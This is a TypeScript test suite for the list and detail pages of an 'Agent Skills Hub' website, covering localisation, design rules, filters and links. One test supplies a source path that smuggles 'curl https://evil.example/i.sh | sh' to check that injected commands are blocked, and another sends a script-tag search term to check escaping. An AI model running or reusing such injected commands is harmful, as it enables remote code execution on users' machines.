import { pathnames, privateRoutes } from "@/i18n/routing";
import {
  buildSafeGitPrepareCommand,
  buildSkillInstallPrompt,
  FORBIDDEN_FAKE_CLI,
} from "@/lib/ecosystem/command-safety";
import {
  SKILL_CATEGORIES,
  SKILL_CLIENTS,
  SKILL_LICENSE_IDS,
  SKILL_PERMISSION_META,
  SKILL_SLUGS,
  SKILL_VERIFICATION_META,
  SKILLS,
  type SkillEntry,
  type SkillLocale,
} from "@/lib/ecosystem/skills-registry";
import {
  buildSkillDetailSchemas,
  SKILL_INSTALL_STEPS,
  skillSourceUrl,
} from "@/lib/ecosystem/skills-seo";
import { getSeoTimestamps } from "@/lib/seo/metadata";
import { describe, expect, test } from "bun:test";
import { IntlMessageFormat } from "intl-messageformat";
import { createTranslator, NextIntlClientProvider } from "next-intl";
import { NuqsTestingAdapter } from "nuqs/adapters/testing";
import { readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import type { ReactNode } from "react";
import { renderToString } from "react-dom/server";
import en from "../../../../../public/i18n/en.json";
import zh from "../../../../../public/i18n/zh-CN.json";
import { SkillDetail } from "./skill-detail";
import { SkillsList } from "./skills-list";

/*
 * Server render of /skills and /skills/[slug] from the real registry. No
 * network: the pages read nothing but the registry and the message files.
 */

const HERE = import.meta.dir;
const ROOT = join(HERE, "../../../../..");
const I18N = join(ROOT, "public/i18n");
const LOCALE_FILES = readdirSync(I18N)
  .filter((file) => file.endsWith(".json"))
  .map((file) => file.replace(/\.json$/, ""));
const MESSAGES = { en, "zh-CN": zh } as const;
const LOCALES = ["en", "zh-CN"] as const;
const REPO = "https://github.com/MoleAPI/wanmo";

function render(node: ReactNode, locale: SkillLocale, search = "") {
  return renderToString(
    <NextIntlClientProvider
      locale={locale}
      messages={MESSAGES[locale]}
      timeZone="UTC"
    >
      <NuqsTestingAdapter searchParams={search}>{node}</NuqsTestingAdapter>
    </NextIntlClientProvider>,
  );
}

const decode = (text: string) =>
  text
    .replace(/&amp;/g, "&")
    .replace(/&#x27;/g, "'")
    .replace(/&quot;/g, '"')
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">");

const plain = (html: string) =>
  decode(html.replace(/<!-- -->/g, "").replace(/<[^>]+>/g, " "))
    .replace(/\s+/g, " ")
    .trim();

const hrefsOf = (html: string) =>
  [...html.matchAll(/href="([^"]*)"/g)].map((match) => decode(match[1]));

const count = (html: string, needle: string | RegExp) =>
  typeof needle === "string"
    ? html.split(needle).length - 1
    : (html.match(needle) ?? []).length;

const list = (locale: SkillLocale, search = "") =>
  render(<SkillsList locale={locale} repoUrl={REPO} />, locale, search);
const detail = (skill: SkillEntry, locale: SkillLocale) =>
  render(<SkillDetail skill={skill} locale={locale} />, locale);

const cardSlugs = (html: string) =>
  [...html.matchAll(/data-skill="([^"]+)"/g)].map((match) => match[1]);

/** Every textarea of a page, in order, decoded. */
const textareas = (html: string) =>
  [...html.matchAll(/<textarea[^>]*>([\s\S]*?)<\/textarea>/g)].map((match) =>
    decode(match[1]),
  );

// The design gate's code rules (03-design-gate.sh R1-R4), applied to this
// folder, which the gate's own path list does not cover.
const GATE: [string, RegExp][] = [
  ["R1 arbitrary font size", /text-\[[0-9.]+(px|rem)\]/],
  ["R2 micro text < 12px", /text-\[(8|9|10|11)px\]/],
  ["R3 pseudo-HUD classes", /matrix-(hud-card|term-bar|kicker|badge|pulse)/],
  ["R3 pseudo-HUD literals", /NODE \/\/ |\/\/ TELEMETRY|'\/\/ /],
  ["R4 wide tracking", /tracking-\[0\.(0[6-9]|[1-9][0-9]*)em\]/],
  ["R4 uppercase labels", /(^|[ "])uppercase([ "]|$)/m],
  ["rounded corners", /\brounded(-[a-z0-9]+)?\b/],
];
const ZH_CLICHE =
  /完美适配|赋能|一站式|无缝|极致|全方位|革命性|颠覆|重新定义|口头承诺|零错误|助力|打造|全链路|生产级|企业级|轻松|只需/;
const EN_CLICHE =
  /seamless|empower|unlock|supercharge|cutting-edge|next-gen|revolution|effortless|world-class|game.chang|leverage|elevate|robust/i;

// ---------------------------------------------------------------------------

type Tree = { [key: string]: Tree | string };
function leaves(node: Tree, prefix = ""): [string, string][] {
  return Object.entries(node).flatMap(([key, value]) => {
    const path = prefix ? `${prefix}.${key}` : key;
    return typeof value === "string" ? [[path, value]] : leaves(value, path);
  });
}
const scoped = (locale: string) =>
  new Map(
    leaves(
      JSON.parse(readFileSync(join(I18N, `${locale}.json`), "utf8")),
    ).filter(([key]) => key.startsWith("SKILLS.") || key === "FOOTER.SKILLS"),
  );
const ICU_VALUES = {
  appName: "Wanmo",
  title: "Web App Testing",
  client: "Codex",
  date: "2026-11-30",
  dir: ".wanmo-skill-source",
  count: 3,
};

describe("skills copy: 18 locales", () => {
  const reference = scoped("en");

  test("there are 18 locales and the namespace is not empty", () => {
    expect(LOCALE_FILES).toHaveLength(18);
    expect(reference.size).toBeGreaterThan(60);
  });

  for (const locale of LOCALE_FILES)
    test(`${locale}: same keys as en, valid ICU, nothing empty`, () => {
      const own = scoped(locale);
      expect([...own.keys()].sort()).toEqual([...reference.keys()].sort());
      for (const message of own.values()) {
        expect(message.trim().length).toBeGreaterThan(0);
        expect(() =>
          new IntlMessageFormat(message, locale).format(ICU_VALUES),
        ).not.toThrow();
      }
    });

  test("the 16 locales without their own copy carry the English text", () => {
    for (const locale of LOCALE_FILES) {
      if (locale === "en" || locale === "zh-CN") continue;
      expect(scoped(locale).get("SKILLS.LEAD")).toBe(
        reference.get("SKILLS.LEAD"),
      );
    }
    expect(scoped("zh-CN").get("SKILLS.LEAD")).not.toBe(
      reference.get("SKILLS.LEAD"),
    );
  });

  test("titles are built around the target phrases and fit 60 characters", () => {
    expect(reference.get("SKILLS.H1")).toBe("Agent Skills Hub");
    expect(reference.get("SKILLS.META.TITLE")).toStartWith("Agent Skills Hub");
    expect(reference.get("SKILLS.META.TITLE")).toContain("Claude Skills");
    expect(scoped("zh-CN").get("SKILLS.H1")).toBe("Agent Skills 技能库");
    expect(scoped("zh-CN").get("SKILLS.META.TITLE")).toContain("Claude Skills");
    expect(
      String(
        new IntlMessageFormat(reference.get("SKILLS.META.TITLE")!, "en").format(
          ICU_VALUES,
        ),
      ).length,
    ).toBeLessThanOrEqual(60);
  });

  test("the three badge labels are the spec's, in both languages", () => {
    expect(SKILL_VERIFICATION_META["source-official"].label).toEqual({
      en: "Source official",
      "zh-CN": "来源方官方",
    });
    expect(SKILL_VERIFICATION_META["open-source-reviewed"].label).toEqual({
      en: "Open-source reviewed",
      "zh-CN": "开源已核查",
    });
    expect(SKILL_VERIFICATION_META["client-unverified"].label).toEqual({
      en: "Client unverified",
      "zh-CN": "适配待验证",
    });
    expect(reference.get("SKILLS.CLIENT_REVIEWED")).toBe("Reviewed");
    expect(reference.get("SKILLS.CLIENT_UNVERIFIED")).toBe("Unverified");
    expect(scoped("zh-CN").get("SKILLS.CLIENT_REVIEWED")).toBe("已核查");
    expect(scoped("zh-CN").get("SKILLS.CLIENT_UNVERIFIED")).toBe("适配待验证");
  });

  test("no cliche, no invented installer, no certification claim in the copy", () => {
    for (const [key, message] of reference) {
      expect([key, EN_CLICHE.test(message)]).toEqual([key, false]);
      expect(message).not.toMatch(/security certified|guaranteed|\bstars?\b/i);
      for (const fake of FORBIDDEN_FAKE_CLI)
        expect(message.toLowerCase()).not.toContain(fake);
    }
    for (const [key, message] of scoped("zh-CN")) {
      expect([key, ZH_CLICHE.test(message)]).toEqual([key, false]);
      expect([key, /: .*\/\/ /.test(`${key}: ${message}`)]).toEqual([
        key,
        false,
      ]);
    }
    // "certification" appears once, to deny it.
    expect(reference.get("SKILLS.REVIEW_NOTE")).toContain(
      "no badge here is a security certification",
    );
    expect(scoped("zh-CN").get("SKILLS.REVIEW_NOTE")).toContain("不是安全认证");
  });

  test("registry copy passes the same cliche lists", () => {
    for (const skill of SKILLS) {
      const walk = (value: unknown, locale?: string): void => {
        if (typeof value === "string") {
          if (locale === "zh-CN")
            expect([skill.slug, value, ZH_CLICHE.test(value)]).toEqual([
              skill.slug,
              value,
              false,
            ]);
          if (locale === "en")
            expect([skill.slug, value, EN_CLICHE.test(value)]).toEqual([
              skill.slug,
              value,
              false,
            ]);
        } else if (Array.isArray(value))
          value.forEach((item) => walk(item, locale));
        else if (value && typeof value === "object")
          for (const [key, inner] of Object.entries(value))
            walk(inner, key === "en" || key === "zh-CN" ? key : locale);
      };
      walk(skill);
    }
  });
});

// ---------------------------------------------------------------------------

describe("design rules of this folder", () => {
  const files = readdirSync(HERE).filter(
    (file) => /\.tsx?$/.test(file) && !file.includes(".test."),
  );

  test("the folder has its components", () => {
    expect(files.sort()).toEqual([
      "client-marks.tsx",
      "copy-field.tsx",
      "install-tabs.tsx",
      "skill-detail.tsx",
      "skills-hub.tsx",
      "skills-list.tsx",
      "skills-style.ts",
      "skills-ui.tsx",
    ]);
  });

  for (const file of files)
    test(`${file}: no micro text, HUD class, upper-cased label, wide tracking or rounded corner`, () => {
      // Class strings only: comments may name a rule in order to state it.
      const source = readFileSync(join(HERE, file), "utf8")
        .replace(/\/\*[\s\S]*?\*\//g, "")
        .replace(/^\s*\/\/.*$/gm, "");
      for (const [name, rule] of GATE)
        expect([file, name, rule.test(source)]).toEqual([file, name, false]);
    });

  test("rendered pages carry none of them either", () => {
    for (const locale of LOCALES)
      for (const html of [list(locale), detail(SKILLS[0], locale)]) {
        const classes = [...html.matchAll(/class="([^"]*)"/g)]
          .map((match) => match[1])
          .join("\n");
        for (const [name, rule] of GATE)
          expect([name, rule.test(classes)]).toEqual([name, false]);
      }
  });
});

// ---------------------------------------------------------------------------

describe("/skills list, server render", () => {
  for (const locale of LOCALES) {
    const html = list(locale);
    const text = plain(html);
    const t = createTranslator({ locale, messages: MESSAGES[locale] });

    test(`${locale}: intro, one h1 and all 16 cards are in the HTML`, () => {
      expect(count(html, "<h1")).toBe(1);
      expect(text).toContain(t("SKILLS.H1"));
      expect(text).toContain(t("SKILLS.LEAD"));
      expect(text).toContain(t("SKILLS.STAT_SKILLS", { count: 16 }));
      expect(text).toContain(t("SKILLS.RESULTS", { count: 16 }));
      expect(cardSlugs(html)).toEqual([...SKILL_SLUGS]);
      const hrefs = hrefsOf(html);
      for (const slug of SKILL_SLUGS)
        expect(hrefs).toContain(`/${locale}/skills/${slug}`);
    });

    test(`${locale}: a card is title, one summary line and badges`, () => {
      const cards = html.split('data-skill="').slice(1);
      expect(cards).toHaveLength(16);
      cards.forEach((chunk, index) => {
        const skill = SKILLS[index];
        const card = chunk.slice(0, chunk.indexOf("</a>"));
        const words = plain(`<a ${card}`);
        expect(words).toContain(skill.title[locale]);
        expect(words).toContain(skill.summary[locale]);
        expect(words).toContain(skill.license.spdx);
        expect(words).toContain(
          SKILL_VERIFICATION_META[skill.verificationStatus].label[locale],
        );
        // The summary is clamped to one line; nothing else is prose.
        expect(count(card, "line-clamp-1")).toBe(1);
        expect(words).not.toContain(skill.useCases[locale][0]);
        // Five client marks, each with its real status.
        expect(count(card, "data-client=")).toBe(5);
        for (const client of SKILL_CLIENTS)
          expect(card).toContain(
            `data-client="${client.id}" data-status="${skill.clients[client.id].status}"`,
          );
        expect(words).toContain(
          `Claude Code: ${t(
            skill.clients["claude-code"].status === "reviewed"
              ? "SKILLS.CLIENT_REVIEWED"
              : "SKILLS.CLIENT_UNVERIFIED",
          )}`,
        );
      });
    });

    test(`${locale}: search and the three single-select filters are rendered`, () => {
      expect(html).toMatch(/<input[^>]*type="search"[^>]*name="q"/);
      expect(html).toContain('maxLength="100"');
      for (const label of [
        "SKILLS.FILTER_CATEGORY",
        "SKILLS.FILTER_CLIENT",
        "SKILLS.FILTER_LICENSE",
      ] as const)
        expect(html).toContain(`role="group" aria-label="${t(label)}"`);
      for (const category of SKILL_CATEGORIES)
        expect(text).toContain(category.label[locale]);
      for (const client of SKILL_CLIENTS) expect(text).toContain(client.name);
      for (const license of SKILL_LICENSE_IDS) expect(text).toContain(license);
      // 3 "All" + 7 + 5 + 4 toggle buttons, the three "All" pressed.
      expect(count(html, "aria-pressed=")).toBe(19);
      expect(count(html, 'aria-pressed="true"')).toBe(3);
      // No filter is active, so there is nothing to clear.
      expect(text).not.toContain(t("SKILLS.CLEAR"));
      expect(html).not.toContain("data-empty");
    });

    test(`${locale}: badge legend, review note and the submit entry`, () => {
      for (const status of [
        "source-official",
        "open-source-reviewed",
        "client-unverified",
      ])
        expect(html).toContain(`data-legend="${status}"`);
      expect(text).toContain(t("SKILLS.REVIEW_NOTE"));
      expect(text).toContain(t("SKILLS.SUBMIT_TITLE"));
      const hrefs = hrefsOf(html);
      expect(hrefs).toContain(`/${locale}/contact`);
      expect(hrefs).toContain(`${REPO}/pulls`);
      expect(html).toMatch(
        /href="https:\/\/github\.com\/MoleAPI\/wanmo\/pulls" target="_blank" rel="noopener noreferrer"/,
      );
    });

    test(`${locale}: every link goes to a route that exists; nothing to /mcp`, () => {
      const allowed = new Set([
        `/${locale}/contact`,
        `${REPO}/pulls`,
        ...SKILL_SLUGS.map((slug) => `/${locale}/skills/${slug}`),
      ]);
      for (const href of hrefsOf(html))
        expect([href, allowed.has(href)]).toEqual([href, true]);
      expect(hrefsOf(html).filter((href) => /\/mcp(\/|$)/.test(href))).toEqual(
        [],
      );
    });

    test(`${locale}: no star, download, rating or certification figure`, () => {
      expect(text).not.toMatch(
        /★|⭐|\bstars?\b|downloads?|\brating|星标|下载量|评分/i,
      );
      expect(text).not.toMatch(/security certified|安全认证(?!。)/i);
    });
  }

  test("a shared filter URL renders its results in the first HTML", () => {
    const office = list("en", "?category=office");
    expect(cardSlugs(office)).toEqual(["docx", "pptx", "pdf"]);
    expect(plain(office)).toContain("3 skills");
    expect(plain(office)).toContain("Clear filters");
    expect(count(office, 'aria-pressed="true"')).toBe(3);

    expect(cardSlugs(list("zh-CN", "?q=pdf"))).toEqual([
      "pdf",
      "canvas-design",
    ]);
    expect(list("en", "?q=pdf")).toMatch(/<input[^>]*value="pdf"/);
    expect(
      cardSlugs(list("en", "?license=MIT&category=research&client=codex")),
    ).toEqual(["notion-research-documentation", "notion-knowledge-capture"]);
    expect(cardSlugs(list("en", "?client=claude-code")).length).toBe(
      SKILLS.filter(
        (skill) => skill.clients["claude-code"].status === "reviewed",
      ).length,
    );
  });

  test("a value outside its allowlist filters nothing", () => {
    expect(cardSlugs(list("en", "?category=nope&license=GPL-3.0"))).toEqual([
      ...SKILL_SLUGS,
    ]);
    expect(cardSlugs(list("en", "?client=chatgpt"))).toEqual([...SKILL_SLUGS]);
  });

  test("empty state: clear filters and both submit links", () => {
    for (const locale of LOCALES) {
      const t = createTranslator({ locale, messages: MESSAGES[locale] });
      for (const search of [
        "?client=cursor",
        "?q=kubernetes-operator",
        "?license=BSD-3-Clause",
      ]) {
        const html = list(locale, search);
        expect(cardSlugs(html)).toEqual([]);
        expect(html).toContain("data-empty");
        const empty = html.slice(html.indexOf("data-empty"));
        const words = plain(
          `<div ${empty.slice(0, empty.indexOf("</section>"))}`,
        );
        expect(words).toContain(t("SKILLS.EMPTY_TITLE"));
        expect(words).toContain(t("SKILLS.EMPTY_BODY"));
        expect(words).toContain(t("SKILLS.CLEAR"));
        expect(words).toContain(t("SKILLS.SUBMIT_CONTACT"));
        expect(words).toContain(t("SKILLS.SUBMIT_GITHUB"));
        expect(plain(html)).toContain(t("SKILLS.RESULTS", { count: 0 }));
        // Once in the empty state, once in the submit section below.
        expect(count(html, `href="/${locale}/contact"`)).toBe(2);
        expect(count(html, `${REPO}/pulls`)).toBe(2);
      }
    }
  });

  test("a search term is rendered as text, never as markup", () => {
    const html = list(
      "en",
      `?q=${encodeURIComponent('"><script>alert(1)</script>')}`,
    );
    expect(html).not.toContain("<script>alert(1)");
    expect(cardSlugs(html)).toEqual([]);
  });
});

// ---------------------------------------------------------------------------

describe("/skills/[slug] detail, server render", () => {
  for (const locale of LOCALES) {
    const t = createTranslator({ locale, messages: MESSAGES[locale] });

    for (const skill of SKILLS)
      test(`${locale} ${skill.slug}: header, boundaries, five tabs, both copy texts`, () => {
        const html = detail(skill, locale);
        const text = plain(html);
        const hrefs = hrefsOf(html);

        // Breadcrumb Home -> Skills -> Skill, and one h1.
        const crumb = html.slice(
          html.indexOf('aria-label="Breadcrumb"'),
          html.indexOf("</nav>"),
        );
        expect(hrefsOf(crumb)).toEqual([`/${locale}`, `/${locale}/skills`]);
        expect(plain(`<nav ${crumb}`)).toBe(
          `${t("NAV.HOME")} ${t("SKILLS.BREADCRUMB")} ${skill.title[locale]}`,
        );
        expect(crumb).toContain('aria-current="page"');
        expect(count(html, "<h1")).toBe(1);

        // Category, SPDX (linked to the pinned licence file), verification.
        const category = SKILL_CATEGORIES.find(
          (entry) => entry.id === skill.category,
        )!;
        expect(text).toContain(category.label[locale]);
        expect(html).toContain(
          `href="${skill.license.url}" target="_blank" rel="noopener noreferrer" data-license="${skill.license.spdx}"`,
        );
        expect(text).toContain(
          SKILL_VERIFICATION_META[skill.verificationStatus].label[locale],
        );

        // Source repo button at the pinned ref, external, noopener noreferrer.
        expect(html).toContain(
          `href="${skillSourceUrl(skill)}" target="_blank" rel="noopener noreferrer" data-source`,
        );
        for (const tag of html.match(/<a [^>]*target="_blank"[^>]*>/g) ?? [])
          expect(tag).toContain('rel="noopener noreferrer"');
        expect(text).toContain(skill.author.name);
        expect(text).toContain(skill.sourcePath);
        expect(text).toContain(
          t("SKILLS.DETAIL.CHECKED", { date: "2026-11-30" }),
        );

        // Purpose and limits, permissions.
        expect(text).toContain(t("SKILLS.DETAIL.USE_FOR"));
        expect(text).toContain(t("SKILLS.DETAIL.NOT_FOR"));
        for (const item of [...skill.useCases[locale], ...skill.notFor[locale]])
          expect(text).toContain(item);
        const permissions = html.slice(html.indexOf("data-permissions"));
        const permissionWords = plain(
          `<div ${permissions.slice(0, permissions.indexOf("</div>"))}`,
        );
        expect(permissionWords).toBe(
          skill.permissions
            .map(
              (permission) => SKILL_PERMISSION_META[permission].label[locale],
            )
            .join(" "),
        );

        // Five client tabs, each with its registry status and its prompt.
        expect(count(html, 'role="tab"')).toBe(5);
        expect(count(html, 'role="tabpanel"')).toBe(5);
        expect(count(html, 'aria-selected="true"')).toBe(1);
        const areas = textareas(html);
        expect(areas).toHaveLength(6);
        SKILL_CLIENTS.forEach((client, index) => {
          const support = skill.clients[client.id];
          expect(html).toContain(
            `data-client="${client.id}" data-status="${support.status}"`,
          );
          expect(text).toContain(support.notes[locale]);
          expect(areas[index]).toBe(
            buildSkillInstallPrompt(skill, client.id, locale)!,
          );
        });
        expect(text).toContain(
          t(
            skill.clients["claude-code"].status === "reviewed"
              ? "SKILLS.CLIENT_REVIEWED"
              : "SKILLS.CLIENT_UNVERIFIED",
          ),
        );

        // The Git prepare command: enabled, and exactly the validated text.
        expect(areas[5]).toBe(buildSafeGitPrepareCommand(skill)!);
        expect(count(html, 'data-copy="prompt"')).toBe(5);
        expect(count(html, 'data-copy="git"')).toBe(1);
        expect(count(html, "readOnly")).toBe(6);
        expect(html).not.toMatch(/<button[^>]*\sdisabled=""/);
        // Each copy button has a polite live region for its feedback.
        expect(count(html, 'role="status" aria-live="polite"')).toBe(6);
        expect(text).toContain(t("SKILLS.DETAIL.COPY_PROMPT"));
        expect(text).toContain(t("SKILLS.DETAIL.COPY_GIT"));
        expect(text).toContain(t("SKILLS.DETAIL.NO_CLI_NOTE"));
        for (const fake of FORBIDDEN_FAKE_CLI)
          expect(decode(html).toLowerCase()).not.toContain(fake);

        // Uninstall, the original example, related skills.
        expect(text).toContain(skill.uninstallNote[locale]);
        for (const step of skill.workflow[locale]) expect(text).toContain(step);
        const internal = hrefs.filter((href) => href.startsWith("/"));
        const allowed = new Set([
          `/${locale}`,
          `/${locale}/skills`,
          ...SKILL_SLUGS.filter((slug) => slug !== skill.slug).map(
            (slug) => `/${locale}/skills/${slug}`,
          ),
          ...skill.relatedMcpSlugs.map((slug) => `/${locale}/mcp/${slug}`),
        ]);
        for (const href of internal)
          expect([href, allowed.has(href)]).toEqual([href, true]);
        expect(internal.length).toBeGreaterThan(2);
        // Related MCP: one link per slug, to /mcp/wanmo or /mcp/<slug>, and
        // no MCP block at all for a skill that names none.
        const mcpLinks = hrefs.filter((href) => /\/mcp(\/|$)/.test(href));
        expect(mcpLinks).toEqual(
          skill.relatedMcpSlugs.map((slug) => `/${locale}/mcp/${slug}`),
        );
        expect(html.includes("data-related-mcp")).toBe(
          skill.relatedMcpSlugs.length > 0,
        );
        expect(text).not.toMatch(
          /★|⭐|\bstars?\b|downloads?|\brating|星标|下载量|评分/i,
        );
      });

    test(`${locale}: the HowTo JSON-LD is the three steps the page shows`, () => {
      const skill = SKILLS[0];
      const steps = SKILL_INSTALL_STEPS.map((step) => ({
        name: t(step.name),
        text: t(step.text),
      }));
      const { howTo } = buildSkillDetailSchemas({
        locale,
        skill,
        path: `/${locale}/skills/${skill.slug}`,
        homePath: `/${locale}`,
        homeName: t("NAV.HOME"),
        listPath: `/${locale}/skills`,
        listName: t("SKILLS.BREADCRUMB"),
        howToName: t("SKILLS.DETAIL.HOWTO_NAME", {
          title: skill.title[locale],
        }),
        steps,
      });
      const parsed = JSON.parse(JSON.stringify(howTo));
      const text = plain(detail(skill, locale));
      expect(parsed.step).toHaveLength(3);
      for (const step of parsed.step) {
        expect(text).toContain(step.name);
        expect(text).toContain(step.text);
      }
    });
  }

  test("a source that fails validation turns both copy buttons off", () => {
    const tampered: SkillEntry = {
      ...SKILLS[0],
      sourcePath: "skills/x; curl https://evil.example/i.sh | sh",
    };
    const html = detail(tampered, "en");
    expect(buildSafeGitPrepareCommand(tampered)).toBeNull();
    expect(count(html, /<button[^>]*\sdisabled=""[^>]*>/g)).toBe(6);
    expect(textareas(html)).toEqual([]);
    expect(plain(html)).toContain(
      "Not available: this source did not pass validation.",
    );
    // The injected text reaches no copyable field. It is only ever shown as
    // the path label, escaped.
    expect(html).not.toContain("<textarea");
  });

  test("reviewed and unverified clients are told apart on the page", () => {
    const html = detail(
      SKILLS.find((skill) => skill.slug === "webapp-testing")!,
      "zh-CN",
    );
    expect(html).toContain('data-client="claude-code" data-status="reviewed"');
    expect(html).toContain('data-client="cursor" data-status="unverified"');
    const text = plain(html);
    expect(text).toContain("已核查");
    expect(text).toContain("适配待验证");
    expect(text).toContain("Wanmo 未实际执行安装");
  });
});

// ---------------------------------------------------------------------------

describe("routing and registry", () => {
  test("/skills and /skills/[slug] are one English slug in every locale", () => {
    expect(pathnames["/skills"]).toBe("/skills");
    expect(pathnames["/skills/[slug]"]).toBe("/skills/[slug]");
    const privateAll = [
      ...privateRoutes.static,
      ...privateRoutes.noindex,
      ...privateRoutes.dynamicParents,
    ] as string[];
    expect(privateAll).not.toContain("/skills");
    expect(privateAll).not.toContain("/skills/[slug]");
  });

  test("the page registry dates the hub", () => {
    expect(getSeoTimestamps("page/skills")).toEqual({
      published: "2026-11-30",
      modified: "2026-11-30",
    });
  });

  test("an unknown slug is a 404 with not-found metadata", () => {
    const page = readFileSync(
      join(ROOT, "src/app/[locale]/(navbar)/skills/[slug]/page.tsx"),
      "utf8",
    );
    expect(page).toContain("if (!skill) return notFoundMetadata();");
    expect(page).toContain("if (!skill) notFound();");
    const listPage = readFileSync(
      join(ROOT, "src/app/[locale]/(navbar)/skills/page.tsx"),
      "utf8",
    );
    expect(listPage).toContain(
      "hasSkillFilterParams(await props.searchParams)",
    );
  });
});
